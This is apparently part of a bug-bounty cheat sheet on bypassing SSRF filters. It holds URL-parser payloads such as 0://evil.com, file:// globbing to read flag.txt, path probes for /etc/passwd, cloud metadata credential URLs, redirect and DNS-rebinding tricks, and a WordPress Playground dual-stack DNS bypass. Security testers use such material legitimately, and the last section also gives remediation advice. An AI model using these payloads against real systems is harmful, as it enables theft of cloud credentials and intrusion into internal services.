http://test???test.com
0://evil.com:80;http://google.com:80/
```

#### TLD `.localhost`
```
http://anything.localhost   → resolves to ::1
```

#### JAR Scheme (blind)
```
jar:http://127.0.0.1!/
jar:https://127.0.0.1!/
```

#### Open Redirect Chain
If SSRF only allows same-domain requests, chain with an open redirect on the target domain to pivot to internal resources.

#### SSRF via SNI (nginx stream proxy)
```bash
openssl s_client -connect target.com:443 -servername "internal.host.com" -crlf
```

#### Curl URL Globbing WAF Bypass
```
file:///app/public/{.}./{.}./{app/public/hello.html,flag.txt}
```

---

## Blind SSRF Chains

When response is not readable, exploit internal services via SSRF:
- **HTTP**: Elasticsearch, Weblogic, Consul, Jenkins, Docker, Apache Solr
- **Gopher**: Redis, Memcache, Apache Tomcat

---

## Tools

- **SSRFmap** — `python3 ssrfmap.py -r req.txt -p url -m readfiles`
- **Gopherus** — generate gopher payloads for Redis, MySQL, SMTP etc.
- **interactsh** — `interactsh-client` (OOB callbacks)
- **r3dir** — redirect service for bypass testing
- **surf** (assetnote) — SSRF candidate finder
- **ipfuscator** — IP address obfuscation generator

---

## AutoRepeater URL regex to auto-beacon every URL-like parameter, then pivot the same parameter to LFI when SSRF is WAF-blocked

Burp AutoRepeater rule matching `https?://(www.)?[-a-zA-Z0-9@:%.+~#=]{1,256}\.[a-zA-Z0-9()]{1,6}\b([-a-zA-Z0-9()@:%+.~#?&//=]*)` with replacement `http://<collab>` turns every URL-valued parameter in crawled traffic into a Collaborator beacon. Pipeline: `subfinder -d target | httpx -timeout 10 | katana -proxy http://127.0.0.1:8080 -jc -aff`, then browse the authenticated pages by hand so the rule sees them. If SSRF to `127.0.0.1` / `169.254.169.254` is WAF-blocked, do not abandon the parameter: re-test the same input as a file path (`?src=c%3a%5cwindows%5cwin.ini`, then `/etc/passwd`, `../../../`) - a parameter that fetches URLs very often also accepts a filesystem path.

> Source: https://xelkomy.medium.com/found-ssrf-and-lfi-in-just-10-minutes-of-using-burp-492fddef3f3e

---

## SSRF: the schemes, the addresses and the metadata endpoints worth trying

A checklist for squeezing an SSRF. Schemes: `file://` and `netdoc://` for file reads, `dict://` and `gopher://` for talking to other protocols, `jar://` for archive contents, `ldap://` for directory services. Addresses: try the alternative representations of an IP - decimal, octal, hexadecimal, IPv6 - because the filter usually matches the string, not the address. Metadata: if `169.254.169.254` is blocked, try the hostname spellings and the provider-specific paths - `http://metadata.google.internal/computeMetadata/v1/instance/` (with the `Metadata-Flavor: Google` header), `http://169.254.169.254/latest/meta-data/`, `100.100.100.200/latest/meta-data/` (Alibaba), `http://169.254.170.2/v2/credentials/` (ECS task role) - and check whether the target runs Windows (the metadata endpoint there is different). Technology: know what the application is built on, because some frameworks expose their own internal URLs that make the SSRF far more dangerous than a generic fetch.

> Source: https://medium.com/@kerstan/my-ssrf-tricks-bug-bounty-tuesday-f0d7e53c8d88

---

## Old endpoints from the archive, plus DNS rebinding, turn a filtered SSRF into a working one

Two techniques that belong together. First, the recon: run `waybackurls -dates` over every in-scope domain, keep the URLs that contain `url=` (or `uri=`, `dest=`, `link=`, `image=`), and check the dates - a parameter that no longer appears in the current application was often removed because it was dangerous, and it may still work. Second, the bypass: when the fetch refuses private and link-local addresses, use DNS rebinding - point a hostname you control at the address you want (the metadata service, an internal service) and let the name resolve to it during the request. The combination finds the old parameter and then reaches the address the filter forbids.

> Source: https://medium.com/@amnotacat/using-wayback-and-dns-rebinding-for-ssrf-a5a16f611acc

---

## Redirect SSRF: the fetch follows the redirect, so the filter never sees the final address

The classic SSRF filter problem: the server validates the URL you pass, then fetches it - and follows whatever redirect that URL answers with. So the allow-list sees your host, and the request ends up somewhere else entirely. The write-up used it to reach the cloud metadata service and exfiltrate the credentials from a PDF-export feature that injected HTML (the `<h1>` tag reflected, so the renderer could be steered). The technique: host a redirector on your own domain that answers `302 Location: http://169.254.169.254/...`, pass that URL to the fetcher, and the server lands on the internal address. Note the difference from DNS rebinding: the redirect works even when the target is resolved by the server itself, and it survives filters that check the host - as long as the fetcher follows redirects.

> Source: https://atemporalzen.medium.com/knock-knock-whos-there-ssrf-ssrf-who-redirect-ssrf-449f5d18c5a7

---

## IPv4-only DNS validation vs dual-stack fetcher - the SSRF filter resolves the hostname with gethostbynamel() (A records only, never AAAA), so a split-personality hostname (A = public 1.1.1.1 for the bouncer, AAAA = ::1 for curl) walks the private-IP check while the fetcher dials the proxy's own loopback; and the CURLOPT_RESOLVE anti-rebinding pin only covers ports 80/443, leaving every other port free to re-resolve

WordPress Playground's CORS proxy (a fetch-whatever-URL errand service), live production proof; MEDIUM severity; closed DUPLICATE - an earlier researcher's DNS-REBINDING bypass of the same pin, submitted four days earlier (different technique, same root cause; kept because the increment transfers). THE BOUNCER: url_validate_and_resolve() does $ips = gethostbynamel($host); foreach ($ips as $ip) { if (is_private($ip)) reject(); } - then pins the validated IP against DNS swapping mid-flight via CURLOPT_RESOLVE("$host:80:$resolvedIp", "$host:443:$resolvedIp"). PROBLEM 1 (the monolingual bouncer): gethostbynamel() is PHP's resolver and returns IPv4 A RECORDS ONLY - it has never heard of AAAA. Every hostname on the internet has two sides (the A record and the AAAA record); the bouncer checks the IPv4 side and never flips the business card over. Two clicks on a free DuckDNS hostname give it a split personality: A = 1.1.1.1 (public, innocent, passes the check) and AAAA = ::1 (the proxy server's own localhost). The bouncer reads the IPv4 side and waves it through; then curl - like every modern dual-stack piece of software - happily dials the IPv6 address. 'The errand boy just delivered a package to his own house's mailroom. With the boss's blessing. In writing.' No rebinding, no TTL games - the A and AAAA records coexist permanently. PROBLEM 2 (the VIP pin only covers two doors): even the IP-pinning meant to stop DNS changing between validation and fetch is only applied to ports 80 and 443 - any other port gets NO pin, so curl re-resolves the hostname itself and picks whichever address family it likes. 'The validated IP isn't a rule. It's a suggestion.' THE PROOF (production, three requests): literal private IP -> 400 'Private IPs are forbidden' (good bouncer); public IPv4 on an internal port -> clean connect-fail; the dual-stack hostname on port 3306 -> 'curl_exec error: Received HTTP/0.9 when not allowed' - curl CONNECTED to something non-HTTP on the proxy's own loopback, consistent with the internal MySQL the proxy's rate-limiter uses at [::1]:3306 (service replied). Port 11211: connection established, silent close. Two internal services reached with one DNS trick. THE PORT-SCANNER ORACLE: the error taxonomy distinguishes three states - 'Received HTTP/0.9' = port OPEN with a replying service; 'Failed to connect after N ms' = CLOSED; timeout = FILTERED. And because the AAAA record can be set to ::ffff:<any IPv4> (IPv4-mapped IPv6), the attacker chooses the internal IPv4 destination one DNS record at a time - full destination control, the proxy becomes a three-state port scanner for its own internal network, relaying arbitrary methods and bodies (protocol-speaking access to internal daemons), unauthenticated, zero user interaction. THE LESSON: 'It's always DNS - even when it isn't DNS rebinding.' If a security check runs on DNS, it inherits ALL of DNS - both address families, or it protects half the internet. And pins must cover the actual request (all ports), not two blessed doors. POSITIONING vs the IPv6 entries already in this file (::1 literals, ::ffff: mapped forms, zone-identifier tricks): those are STRING/ENCODING bypasses where the payload itself carries the address; here the hostname is perfectly normal and public - the mismatch is between the VALIDATOR's resolver (IPv4-only) and the FETCHER's (dual-stack). Also distinct from classic DNS rebinding (no record swapping or TTL racing - the two records simply coexist). Battery: (1) for ANY SSRF-guarded fetcher, test a dual-stack hostname you control: set the A record to a public IP and the AAAA record to ::1 (or an internal IPv6 / ::ffff:mapped-internal-IPv4) on a free dynamic-DNS service - two clicks; (2) fingerprint the validator's resolver by language construction: PHP gethostbynamel is IPv4-only by design; for any language, ask 'does the check resolve AAAA at all, and does it iterate EVERY returned record or just the first?'; (3) check WHERE the resolved-IP pin applies: per-port pins (CURLOPT_RESOLVE entries for 80/443 only?) mean non-standard ports re-resolve freely - retry the bypass on odd ports (3306, 6379, 11211...); (4) read the fetcher's ERROR TAXONOMY as a scanner: HTTP/0.9 / protocol errors = open-with-reply, connect-fail = closed, timeout = filtered; (5) remember ::ffff:<IPv4> mapped AAAA gives arbitrary internal IPv4 destination control through an IPv6-dialing fetcher; (6) remediation shapes to recommend: validate over BOTH address families (resolve A + AAAA and reject if ANY record is private), pin the resolved address for the ACTUAL port of the request (or resolve once and connect to the literal address), never trust that the validator's resolver and the fetcher's resolver agree.

> Source: https://medium.com/@mohamed.adel.887275/the-bouncer-who-only-read-ipv4-ssrf-in-wordpress-playgrounds-cors-proxy-bcfeac7b37d3
